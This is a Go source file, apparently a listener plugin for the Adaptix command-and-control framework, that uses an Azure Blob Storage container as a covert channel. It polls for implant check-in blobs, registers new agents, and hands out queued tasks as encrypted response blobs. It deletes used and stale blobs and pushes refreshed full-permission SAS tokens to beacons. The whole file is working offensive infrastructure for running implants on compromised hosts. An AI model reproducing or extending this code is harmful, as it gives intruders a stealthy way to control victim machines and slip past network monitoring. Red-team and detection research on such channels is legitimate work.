package main

import (
	"context"
	"encoding/json"
	"fmt"
	"strings"
	"sync"
	"time"

	adaptix "github.com/Adaptix-Framework/axc2/v2"
	"github.com/Azure/azure-sdk-for-go/sdk/storage/azblob"
	"github.com/Azure/azure-sdk-for-go/sdk/storage/azblob/sas"

	"nonameax/naxwire"
)

type blobServer struct {
	name           string
	storageAccount string
	containerName  string
	accessKey      string
	sasToken       string
	sasExpiry      time.Time
	sasExpiryDays  int
	encryptKey     []byte
	pollIntervalMs uint32
	pollAttempts   uint32
	staleTTL       time.Duration
	baseURL        string
	ts             adaptix.Teamserver

	sharedKeyCred *sas.SharedKeyCredential
	client        *azblob.Client
	agentIDMap    sync.Map

	mu     sync.Mutex
	cancel context.CancelFunc
	done   chan struct{}
}

func (s *blobServer) profileJSON() ([]byte, error) {
	profile := map[string]any{
		"transport":       "blob",
		"storage_account": s.storageAccount,
		"container_name":  s.containerName,
		"sas_token":       s.sasToken,
		"encrypt_key":     fmt.Sprintf("%x", s.encryptKey),
		"poll_interval":   s.pollIntervalMs,
		"poll_attempts":   s.pollAttempts,
	}
	return json.Marshal(profile)
}

/* ========= [ SAS token generation ] ========= */

func (s *blobServer) generateSAS(expiryDays int) (string, time.Time, error) {
	if s.sharedKeyCred == nil {
		return "", time.Time{}, fmt.Errorf("no access key configured — cannot generate SAS")
	}
	expiry := time.Now().UTC().Add(time.Duration(expiryDays) * 24 * time.Hour)
	perms := sas.ContainerPermissions{Read: true, Add: true, Create: true, Write: true, Delete: true, List: true}
	sv := sas.BlobSignatureValues{
		Protocol:      sas.ProtocolHTTPS,
		ExpiryTime:    expiry,
		Permissions:   perms.String(),
		ContainerName: s.containerName,
	}
	qp, err := sv.SignWithSharedKey(s.sharedKeyCred)
	if err != nil {
		return "", time.Time{}, fmt.Errorf("sign SAS: %w", err)
	}
	return qp.Encode(), expiry, nil
}

func (s *blobServer) refreshSASIfNeeded() bool {
	if s.sharedKeyCred == nil {
		return false
	}
	threshold := time.Now().UTC().Add(24 * time.Hour)
	if s.sasExpiry.After(threshold) {
		return false
	}
	token, expiry, err := s.generateSAS(s.sasExpiryDays)
	if err != nil {
		blobLogErr("SAS refresh failed: %v", err)
		return false
	}
	s.mu.Lock()
	s.sasToken = token
	s.sasExpiry = expiry
	s.mu.Unlock()

	s.rebuildClient()
	blobLogOk("SAS refreshed, new expiry: %s", expiry.Format(time.RFC3339))
	return true
}

func (s *blobServer) rebuildClient() {
	if s.sharedKeyCred != nil {
		return
	}
	serviceURL := fmt.Sprintf("https://%s.blob.core.windows.net/?%s", s.storageAccount, s.sasToken)
	client, err := azblob.NewClientWithNoCredential(serviceURL, nil)
	if err != nil {
		blobLogErr("rebuild client after SAS refresh: %v", err)
		return
	}
	s.client = client
}

func (s *blobServer) currentSASToken() string {
	s.mu.Lock()
	defer s.mu.Unlock()
	return s.sasToken
}

/* ========= [ lifecycle ] ========= */

func (s *blobServer) start() error {
	serviceURL := fmt.Sprintf("https://%s.blob.core.windows.net", s.storageAccount)
	var client *azblob.Client
	var err error
	if s.sharedKeyCred != nil {
		client, err = azblob.NewClientWithSharedKeyCredential(serviceURL, s.sharedKeyCred, nil)
	} else {
		client, err = azblob.NewClientWithNoCredential(serviceURL+"/?"+s.sasToken, nil)
	}
	if err != nil {
		return fmt.Errorf("blob listener: create azure client: %w", err)
	}
	s.client = client

	initCtx, initCancel := context.WithTimeout(context.Background(), 15*time.Second)
	defer initCancel()
	_, err = s.client.CreateContainer(initCtx, s.containerName, nil)
	if err != nil && !strings.Contains(err.Error(), "ContainerAlreadyExists") {
		blobLogInfo("container create note: %v", err)
	}

	ctx, cancel := context.WithCancel(context.Background())
	s.cancel = cancel
	s.done = make(chan struct{})

	go s.pollLoop(ctx)

	blobLogOk("started: account=%s container=%s poll=%dms stale_ttl=%s", s.storageAccount, s.containerName, s.pollIntervalMs, s.staleTTL)
	return nil
}

func (s *blobServer) stop() error {
	if s.cancel != nil {
		s.cancel()
		<-s.done
		s.cancel = nil
	}
	blobLogInfo("stopped: %s", s.name)
	return nil
}

/* ========= [ poll loop ] ========= */

func (s *blobServer) pollLoop(ctx context.Context) {
	defer close(s.done)

	interval := time.Duration(s.pollIntervalMs) * time.Millisecond
	pollTicker := time.NewTicker(interval)
	defer pollTicker.Stop()

	sweepTicker := time.NewTicker(60 * time.Second)
	defer sweepTicker.Stop()

	sasCheckTicker := time.NewTicker(5 * time.Minute)
	defer sasCheckTicker.Stop()

	for {
		select {
		case <-ctx.Done():
			return
		case <-pollTicker.C:
			s.pollOnce(ctx)
		case <-sweepTicker.C:
			s.sweepStaleBlobs(ctx)
		case <-sasCheckTicker.C:
			s.refreshSASIfNeeded()
		}
	}
}

func (s *blobServer) pollOnce(ctx context.Context) {
	pager := s.client.NewListBlobsFlatPager(s.containerName, &azblob.ListBlobsFlatOptions{
		Prefix: strPtr("c_"),
	})

	for pager.More() {
		page, err := pager.NextPage(ctx)
		if err != nil {
			if ctx.Err() != nil {
				return
			}
			blobLogErr("list blobs: %v", err)
			return
		}
		for _, blob := range page.Segment.BlobItems {
			if blob.Name == nil {
				continue
			}
			s.handleCheckinBlob(ctx, *blob.Name)
		}
	}
}

/* ========= [ stale blob sweep ] ========= */

func (s *blobServer) sweepStaleBlobs(ctx context.Context) {
	if s.staleTTL <= 0 {
		return
	}
	cutoff := time.Now().UTC().Add(-s.staleTTL)
	deleted := 0

	pager := s.client.NewListBlobsFlatPager(s.containerName, nil)
	for pager.More() {
		page, err := pager.NextPage(ctx)
		if err != nil {
			if ctx.Err() != nil {
				return
			}
			blobLogErr("sweep list: %v", err)
			return
		}
		for _, blob := range page.Segment.BlobItems {
			if blob.Name == nil || blob.Properties == nil || blob.Properties.LastModified == nil {
				continue
			}
			if blob.Properties.LastModified.Before(cutoff) {
				if err := s.deleteBlob(ctx, *blob.Name); err == nil {
					deleted++
				}
			}
		}
	}
	if deleted > 0 {
		blobLogInfo("sweep: deleted %d stale blobs (TTL=%s)", deleted, s.staleTTL)
	}
}

/* ========= [ checkin handling ] ========= */

func (s *blobServer) handleCheckinBlob(ctx context.Context, blobName string) {
	sid, _, ok := parseBlobName(blobName, "c_")
	if !ok {
		return
	}

	data, err := s.downloadBlob(ctx, blobName)
	if err != nil {
		blobLogErr("download %s: %v", blobName, err)
		return
	}

	responseFrames := s.routeCheckin(sid, data)

	if len(responseFrames) > 0 {
		respName := "r_" + blobName[2:]
		if err := s.uploadBlob(ctx, respName, responseFrames); err != nil {
			blobLogErr("upload response %s: %v", respName, err)
			return
		}
	}

	if err := s.deleteBlob(ctx, blobName); err != nil {
		blobLogErr("delete %s: %v", blobName, err)
	}
}

func (s *blobServer) routeCheckin(beaconID string, clientData []byte) []byte {
	var adaptixID int64
	register := false

	if cachedID, ok := s.agentIDMap.Load(beaconID); ok {
		candidate := cachedID.(int64)
		if s.ts != nil && s.ts.TsAgentIsExists(candidate) {
			adaptixID = candidate
			_ = s.ts.TsAgentProcessData(adaptixID, clientData)
		} else {
			s.agentIDMap.Delete(beaconID)
			register = true
		}
	} else if s.ts != nil {
		if id, found := s.ts.TsAgentIdByUID([]byte(beaconID)); found {
			adaptixID = id
			s.agentIDMap.Store(beaconID, id)
			_ = s.ts.TsAgentProcessData(adaptixID, clientData)
		} else {
			register = true
		}
	}

	if register && s.ts != nil {
		beatWithId := make([]byte, 16+16+len(clientData))
		copy(beatWithId[:16], beaconID)
		copy(beatWithId[16:32], s.encryptKey)
		copy(beatWithId[32:], clientData)
		agentDataRes, err := s.ts.TsAgentCreate(agentWatermark, []byte(beaconID), beatWithId, s.name, "", true)
		if err == nil {
			adaptixID = agentDataRes.Id
			s.agentIDMap.Store(beaconID, adaptixID)
			blobLogOk("new agent: sid=%s adaptixID=%d", beaconID, adaptixID)
		} else {
			blobLogErr("TsAgentCreate: sid=%s err=%v", beaconID, err)
			return nil
		}
	}

	if adaptixID != 0 && s.ts != nil {
		_ = s.ts.TsAgentSetTick(adaptixID, s.name)
	}

	if adaptixID == 0 || s.ts == nil {
		return s.encryptedNoTasks()
	}

	if !s.isHeartbeatBlob(clientData) {
		return s.encryptedNoTasks()
	}

	hosted, _, err := s.ts.TsAgentGetHostedAll(adaptixID, 0x12c0000)
	if err != nil || len(hosted) == 0 {
		hosted = s.encryptedNoTasks()
	}

	hosted = s.maybePrependSASRefresh(hosted)
	return hosted
}

func (s *blobServer) encryptedNoTasks() []byte {
	frame := naxwire.EncodeFrame(naxwire.WireTypeNoTasks, nil)
	enc, err := naxwire.EncryptCBCRandomIV(s.encryptKey, frame)
	if err != nil {
		blobLogErr("encryptedNoTasks: %v", err)
		return frame
	}
	return enc
}

/* Prepend a PROFILE frame with refreshed SAS when token is within 24h of expiry */
func (s *blobServer) maybePrependSASRefresh(hosted []byte) []byte {
	if s.sharedKeyCred == nil {
		return hosted
	}
	threshold := time.Now().UTC().Add(24 * time.Hour)
	if s.sasExpiry.After(threshold) {
		return hosted
	}
	bp := naxwire.BlobProfile{
		SasToken:       s.currentSASToken(),
		PollAttempts:   s.pollAttempts,
		PollIntervalMs: s.pollIntervalMs,
	}
	profBody := naxwire.EncodeBlobProfile(&bp)
	profFrame := naxwire.EncodeFrame(naxwire.WireTypeProfile, profBody)
	return append(profFrame, hosted...)
}

/* isHeartbeatBlob decrypts the outer envelope and peeks at the wire type.
 * Returns true for heartbeat/register frames, false for result frames.
 * TsAgentGetHostedAll marks tasks as dispatched, so it must only be called
 * for heartbeats — the beacon's NaxSendResult discards the response body,
 * so tasks returned alongside a result blob are silently lost. */
func (s *blobServer) isHeartbeatBlob(clientData []byte) bool {
	plain, err := naxwire.DecryptCBC(s.encryptKey, clientData)
	if err != nil || len(plain) < 6 {
		return true
	}
	wireType := plain[0]
	return wireType == naxwire.WireTypeHeartbeat || wireType == naxwire.WireTypeRegister
}

/* ========= [ Azure Blob helpers ] ========= */

func (s *blobServer) downloadBlob(ctx context.Context, blobName string) ([]byte, error) {
	resp, err := s.client.DownloadStream(ctx, s.containerName, blobName, nil)
	if err != nil {
		return nil, err
	}
	body := resp.Body
	defer body.Close()

	buf := make([]byte, 0, 4096)
	tmp := make([]byte, 4096)
	for {
		n, readErr := body.Read(tmp)
		if n > 0 {
			buf = append(buf, tmp[:n]...)
		}
		if readErr != nil {
			break
		}
	}
	return buf, nil
}

func (s *blobServer) uploadBlob(ctx context.Context, blobName string, data []byte) error {
	_, err := s.client.UploadBuffer(ctx, s.containerName, blobName, data, nil)
	return err
}

func (s *blobServer) deleteBlob(ctx context.Context, blobName string) error {
	_, err := s.client.DeleteBlob(ctx, s.containerName, blobName, nil)
	return err
}

func parseBlobName(name, prefix string) (sid string, nonce string, ok bool) {
	if !strings.HasPrefix(name, prefix) {
		return "", "", false
	}
	if !strings.HasSuffix(name, ".dat") {
		return "", "", false
	}
	core := name[len(prefix) : len(name)-4]
	idx := strings.Index(core, "_")
	if idx < 1 {
		return "", "", false
	}
	return core[:idx], core[idx+1:], true
}

func strPtr(s string) *string { return &s }

func isValidBeaconID(s string) bool {
	if len(s) != 16 {
		return false
	}
	for _, c := range s {
		if !((c >= '0' && c <= '9') || (c >= 'a' && c <= 'f') || (c >= 'A' && c <= 'F')) {
			return false
		}
	}
	return true
}
